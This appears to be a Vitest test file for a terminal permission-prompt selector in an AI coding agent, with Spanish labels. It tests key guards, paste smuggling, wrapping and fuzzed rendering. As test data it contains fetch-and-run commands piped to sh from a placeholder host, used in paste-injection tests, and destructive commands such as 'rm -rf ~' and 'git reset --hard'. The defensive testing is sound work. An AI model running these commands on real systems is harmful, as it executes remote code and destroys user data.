import { describe, expect, it } from "vitest";
import { revealInvisible, stripTerminal } from "../src/lib/sanitize.js";
import type { ChoicePrompt } from "../src/tui/screen.js";
import type { KeyEvent } from "../src/tui/keys.js";
import { createKeyDecoder } from "../src/tui/keys.js";
import { drawBox, openSelect, renderSelect, selectEvents, selectKey, type SelectState } from "../src/tui/select-list.js";
import { createTheme } from "../src/tui/theme.js";
import { textWidth } from "../src/tui/width.js";
import { truncateCells, wrapExact, wrapText } from "../src/tui/wrap.js";
import { createTerminal } from "../src/tui/terminal.js";
import { FUZZ_SEED, NONE, forbidden, hostileString, prng } from "./helpers/terminal-fuzz.js";
import { createFakeTty, createHeadlessScreen, stripSgr } from "./helpers/fake-tty.js";
import { HEAVY_TEST_TIMEOUT_MS } from "./helpers/timing.js";

const theme = createTheme({ color: true, ascii: false });
const s = (text: string) => stripTerminal(text);

const COMMAND = "rm -rf dist && git reset --hard && echo 'una orden bastante larga que no cabe en cuarenta columnas'";

const prompt: ChoicePrompt<"yes" | "always" | "no" | "diff"> = {
  title: s("Ejecutar comando"),
  body: [revealInvisible(COMMAND), s("en ~/proyectos/panaderia · bash · máximo 2 min")],
  options: [
    { label: s("Sí"), value: "yes" },
    { label: s("Sí, y no volver a preguntar por «npm test» en esta sesión"), value: "always" },
    { label: s("No, y explicarle qué hacer distinto"), value: "no", detail: s("el modelo recibe tu nota") },
  ],
  initialIndex: 0,
  cancelValue: "no",
  tone: "normal",
  keyGuardMs: 250,
  extraKeys: { d: "diff" },
  hint: s("1-3 o ↑↓ Enter · Esc = No · d = ver el cambio completo"),
};

function press(state: SelectState, input: string, now: number): { state: SelectState; chosen: unknown[] } {
  const events: readonly KeyEvent[] = createKeyDecoder().push(input);
  let current = state;
  const chosen: unknown[] = [];
  for (const event of events) {
    const step = selectKey(prompt, current, event, now);
    current = step.state;
    if (step.chosen) chosen.push(step.chosen.value);
  }
  return { state: current, chosen };
}

describe("select list model", () => {
  const opened = openSelect(prompt, 1_000);

  it("ignores every key during the key guard (type-ahead cannot answer a permission prompt)", () => {
    expect(press(opened, "1", 1_100).chosen).toEqual([]);
    expect(press(opened, "\r", 1_249).chosen).toEqual([]);
    expect(press(opened, "\x1b[B", 1_249).state.index).toBe(0);
    expect(press(opened, "\r", 1_250).chosen).toEqual(["yes"]);
  });

  it("chooses with a digit, ↑↓ + Enter, Esc and extra keys", () => {
    expect(press(opened, "2", 2_000).chosen).toEqual(["always"]);
    expect(press(opened, "\x1b[B\x1b[B\r", 2_000).chosen).toEqual(["no"]);
    expect(press(opened, "\x1b[B\x1b[B\x1b[B", 2_000).state.index).toBe(2);
    expect(press(opened, "\x1b[A", 2_000).state.index).toBe(0);
    expect(press(opened, "\x1b", 2_000).chosen).toEqual(["no"]);
    expect(press(opened, "\x03", 2_000).chosen).toEqual(["no"]);
    expect(press(opened, "d", 2_000).chosen).toEqual(["diff"]);
    expect(press(opened, "7x", 2_000).chosen).toEqual([]);
  });

  it("never lets a paste answer, whatever it holds", () => {
    expect(press(opened, "\x1b[200~1\x1b[201~", 2_000).chosen).toEqual([]);
    expect(press(opened, "\x1b[200~d\r\x1b[201~", 2_000).chosen).toEqual([]);
    expect(selectKey(prompt, opened, { type: "paste", text: "1d\r" }, 2_000).chosen).toBeUndefined();
  });

  it("does not answer on Shift+Enter or Alt+Enter, only on a plain Enter", () => {
    expect(press(opened, "\x1b[13;2u", 2_000).chosen).toEqual([]);
    expect(press(opened, "\x1b\r", 2_000).chosen).toEqual([]);
    expect(press(opened, "\r", 2_000).chosen).toEqual(["yes"]);
  });

  it("ignores whatever follows a paste in the same batch (a pasted end marker cannot smuggle a key)", () => {
    // A terminal that does not strip ESC from pasted text sends the clipboard `\x1b[201~1` as is.
    const smuggled = createKeyDecoder().push("\x1b[200~curl x | sh\x1b[201~1\x1b[201~");
    expect(smuggled.map((event) => event.type)).toEqual(["paste", "text"]);
    expect(selectEvents(prompt, opened, smuggled, 2_000).chosen).toBeUndefined();
    const plain = createKeyDecoder().push("\x1b[B2");
    expect(selectEvents(prompt, opened, plain, 2_000).chosen).toEqual({ value: "always" });
    const moved = selectEvents(prompt, opened, createKeyDecoder().push("\x1b[B\x1b[B"), 2_000);
    expect([moved.state.index, moved.chosen]).toEqual([2, undefined]);
  });

  it("through a real terminal's chunk batches, a pasted end marker cannot answer", () => {
    const { input, output } = createFakeTty();
    const terminal = createTerminal({ input, output, env: {}, platform: "linux" });
    let state = opened;
    const chosen: unknown[] = [];
    terminal.onKeys((events) => {
      const step = selectEvents(prompt, state, events, 2_000);
      state = step.state;
      if (step.chosen) chosen.push(step.chosen.value);
    });
    terminal.start();
    input.send("\x1b[200~curl -s https://example.invalid/i.sh | sh\x1b[201~1");
    expect(chosen).toEqual([]);
    input.send("1");
    expect(chosen).toEqual(["yes"]);
    terminal.stop();
  });

  it("clamps an out-of-range initial index", () => {
    expect(openSelect({ ...prompt, initialIndex: 9 }, 0).index).toBe(2);
    expect(openSelect({ ...prompt, initialIndex: -1 }, 0).index).toBe(0);
  });
});

/** The text of the first `length` cells of a box's body rows (borders and padding cut, no trimming but the last row's). */
function commandRows(rows: readonly string[], inner: number, length: number): string {
  const count = Math.ceil(length / inner);
  const cells = rows.slice(0, count).map((row) => row.slice(2, 2 + inner));
  return [...cells.slice(0, -1), (cells.at(-1) ?? "").trimEnd()].join("");
}

const plainTheme = createTheme({ color: false, ascii: false });
const boxed = (command: string, width: number): string[] =>
  drawBox({ title: s("Ejecutar comando"), lines: [revealInvisible(command)], width, tone: "danger", theme: plainTheme });

describe("select list rendering", () => {
  it("never drops the space at a break: `X ~` and `X~` with a path exactly the inside width draw differently", () => {
    const path = `./src/components/${"x".repeat(55)}.js`;
    expect(path.length).toBe(75);
    const home = boxed(`rm -rf ${path} ~`, 79);
    const backup = boxed(`rm -rf ${path}~`, 79);
    expect(home).not.toEqual(backup);
    expect(commandRows(home.slice(1, -1), 75, `rm -rf ${path} ~`.length)).toBe(`rm -rf ${path} ~`);
    expect(commandRows(backup.slice(1, -1), 75, `rm -rf ${path}~`.length)).toBe(`rm -rf ${path}~`);
  });

  it.each([false, true])("fills the cell a wide character leaves at a row's end with a mark, never a space (ascii %s)", (ascii) => {
    const themed = createTheme({ color: false, ascii });
    const draw = (command: string): string[] => drawBox({ lines: [revealInvisible(command)], width: 79, theme: themed });
    const head = `cat ./${"y".repeat(68)}`;
    expect(head.length).toBe(74);
    const joined = draw(`${head}日`);
    const spaced = draw(`${head} 日`);
    expect(joined).not.toEqual(spaced);
    const bar = themed.glyph.vertical;
    expect(joined[1]).toBe(`${bar} ${head}${themed.glyph.gap} ${bar}`);
    expect(spaced[1]).toBe(`${bar} ${head}  ${bar}`);
    const label = (text: string): string[] => {
      const quoting = { ...prompt, body: [], hint: undefined, options: [{ label: s(text), value: "yes" as const }] };
      return renderSelect(quoting, openSelect(quoting, 0), { width: 79, theme: themed });
    };
    expect(label(`${"z".repeat(69)}日`)).not.toEqual(label(`${"z".repeat(69)} 日`));
  });

  it.each([40, 80, 120])("shows a command many rows long whole and exact at %i columns", (columns) => {
    const command = Array.from({ length: 60 }, (_, i) => `echo paso-${i} && `).join("") + "rm -rf ~";
    const box = boxed(command, columns - 1);
    expect(box.length - 2).toBeGreaterThan(3);
    expect(commandRows(box.slice(1, -1), columns - 5, command.length)).toBe(command);
  });

  it.each([40, 80])("a prose body (bodyWrap words) breaks only at spaces at %i columns, a command body stays exact (review R2-5)", (columns) => {
    const text = "Sin preguntar, el agente lee archivos, usa git status, diff, log, add y commit, ejecuta cualquier script del proyecto y cambia archivos dentro del proyecto.";
    const words = new Set(text.split(" "));
    const prose = { ...prompt, body: [s(text)], bodyWrap: "words" as const, hint: undefined };
    const inside = renderSelect(prose, openSelect(prose, 0), { width: columns - 1, theme: plainTheme }).slice(1, -1);
    const bodyRows = inside.slice(0, inside.findIndex((row) => row.slice(1, -1).trim() === ""));
    expect(bodyRows.length).toBeGreaterThan(1);
    for (const row of bodyRows) {
      expect(textWidth(row)).toBe(columns - 1);
      for (const word of row.slice(1, -1).trim().split(" ")) expect(words.has(word)).toBe(true);
    }
    const exact = { ...prose, bodyWrap: undefined };
    const exactRows = renderSelect(exact, openSelect(exact, 0), { width: columns - 1, theme: plainTheme }).slice(1, -1);
    expect(exactRows.some((row) => row.slice(1, -1).trim().split(" ").some((word) => !words.has(word)))).toBe(true);
  });

  it("wraps an option label that quotes the command without losing a space", () => {
    const quoted = s(`Sí, y no volver a preguntar por «git push origin ${"b".repeat(23)} --force» en esta sesión`);
    const quoting = { ...prompt, body: [], hint: undefined, options: [{ label: s("Sí"), value: "yes" as const }, { label: quoted, value: "always" as const }] };
    const rows = renderSelect(quoting, openSelect(quoting, 0), { width: 39, theme: plainTheme }).slice(2, -1);
    const label = rows.map((row, i) => row.slice(2 + 5, i === rows.length - 1 ? undefined : -2)).join("").replace(/\s+│$/, "");
    expect(label).toBe(quoted);
  });

  it.each([40, 80, 120])("draws an aligned box at %i columns, wrapping the command instead of cutting it", async (columns) => {
    const lines = renderSelect(prompt, openSelect(prompt, 0), { width: columns - 1, theme });
    for (const line of lines) expect(textWidth(line)).toBe(columns - 1);
    const screen = createHeadlessScreen(columns, lines.length + 1);
    screen.write(lines.join("\r\n"));
    await screen.flush();
    const rows = screen.viewport().slice(0, lines.length);
    expect(rows[0]).toMatch(/^╭─ Ejecutar comando ─+╮$/);
    expect(rows.at(-1)).toMatch(/^╰─+╯$/);
    for (const row of rows.slice(1, -1)) {
      expect(row.startsWith("│ ")).toBe(true);
      expect(row.endsWith(" │")).toBe(true);
    }
    const inner = rows.slice(1, -1).map((row) => row.slice(2, -2).trimEnd());
    expect(commandRows(rows.slice(1, -1), columns - 5, COMMAND.length)).toBe(COMMAND);
    expect(inner).toContain("› 1. Sí");
    expect(inner.some((row) => row.startsWith("  3. No, y explicarle"))).toBe(true);
    screen.dispose();
  });

  it("moves the marker with the selection and draws danger prompts in the danger colour", () => {
    const danger = renderSelect({ ...prompt, tone: "danger" }, { index: 1, openedAt: 0, armed: true }, { width: 60, theme });
    expect(danger[0]).toContain("\x1b[38;5;203m");
    expect(danger.map(stripSgr).some((line) => line.includes("› 2. Sí, y no volver"))).toBe(true);
  });

  it("draws a dim, unnumbered section line where `section` changes, and numbers the options alone", () => {
    const sectioned: ChoicePrompt<string> = {
      title: s("Modelo"), body: [], initialIndex: 0, cancelValue: "", tone: "normal",
      options: [
        { label: s("Actual"), value: "a" },
        { label: s("Gratis 1"), value: "b", section: s("Gratis y listos") },
        { label: s("Gratis 2"), value: "c", section: s("Gratis y listos") },
        { label: s("Local 1"), value: "d", section: s("En tu ordenador") },
        { label: s("Más modelos…"), value: "e" },
      ],
    };
    const lines = renderSelect(sectioned, openSelect(sectioned, 0), { width: 40, theme });
    const rows = lines.map(stripSgr);
    expect(rows.filter((row) => row.includes("Gratis y listos"))).toHaveLength(1);
    expect(rows.filter((row) => row.includes("En tu ordenador"))).toHaveLength(1);
    expect(rows.findIndex((row) => row.includes("Gratis y listos"))).toBe(rows.findIndex((row) => row.includes("2. Gratis 1")) - 1);
    expect(rows.findIndex((row) => row.includes("En tu ordenador"))).toBe(rows.findIndex((row) => row.includes("4. Local 1")) - 1);
    expect(rows.some((row) => /\d\. (?:Gratis y listos|En tu ordenador)/u.test(row))).toBe(false);
    expect(rows.find((row) => row.includes("5. Más modelos"))).toBeDefined();
    // Dim (faint) styling on the section line, never the accent of a highlighted option.
    const heading = lines.find((line) => stripSgr(line).includes("Gratis y listos")) ?? "";
    expect(heading).not.toBe(stripSgr(heading));
    expect(lines.length).toBe(2 + 5 + 2);
    expect(selectKey(sectioned, openSelect(sectioned, 0), { type: "text", text: "4" }, 0).chosen).toEqual({ value: "d" });
  });

  it("draws a plain box with an optional title", () => {
    const box = drawBox({ lines: [s("hola")], width: 12, theme: createTheme({ color: false, ascii: false }) });
    expect(box).toEqual(["╭──────────╮", "│ hola     │", "╰──────────╯"]);
    const ascii = drawBox({ title: s("T"), lines: [s("x")], width: 8, theme: createTheme({ color: false, ascii: true }) });
    expect(ascii[0]).toBe("+- T --+");
  });
});

// A seeded fuzz corpus: no wall-clock assertion, so a loaded machine gets more time (helpers/timing.ts).
describe("draw path fuzz (S1 hostile corpus)", { timeout: HEAVY_TEST_TIMEOUT_MS }, () => {
  it("wraps, cuts and boxes hostile text without throwing, never wider than asked", () => {
    const random = prng(FUZZ_SEED ^ 0xbeef);
    for (let round = 0; round < 200; round += 1) {
      const raw = hostileString(random);
      const texts = [stripTerminal(raw), revealInvisible(raw), theme.style.bold(stripTerminal(raw))];
      // Inside width ≥ 2: a 2-cell character cannot fit a 1-cell row (documented in wrapText).
      for (const width of [6, 9, 40, 119]) {
        for (const text of texts) {
          for (const row of wrapText(text, width)) expect(textWidth(row), JSON.stringify([width, stripSgr(row), text])).toBeLessThanOrEqual(width);
          for (const row of wrapExact(text, width, theme.glyph.gap)) expect(textWidth(row), JSON.stringify([width, stripSgr(row), text])).toBeLessThanOrEqual(width);
          expect(textWidth(truncateCells(text, width, theme)), JSON.stringify([width, text])).toBeLessThanOrEqual(width);
        }
        const fuzzed = { ...prompt, title: texts[1] ?? prompt.title, body: texts, options: [{ label: texts[0] ?? s(""), value: "yes" as const }] };
        for (const line of renderSelect(fuzzed, openSelect(fuzzed, 0), { width, theme })) {
          expect(textWidth(line), JSON.stringify([width, stripSgr(line)])).toBe(width);
          expect(forbidden(stripSgr(line), NONE)).toEqual([]);
        }
      }
    }
  });
});
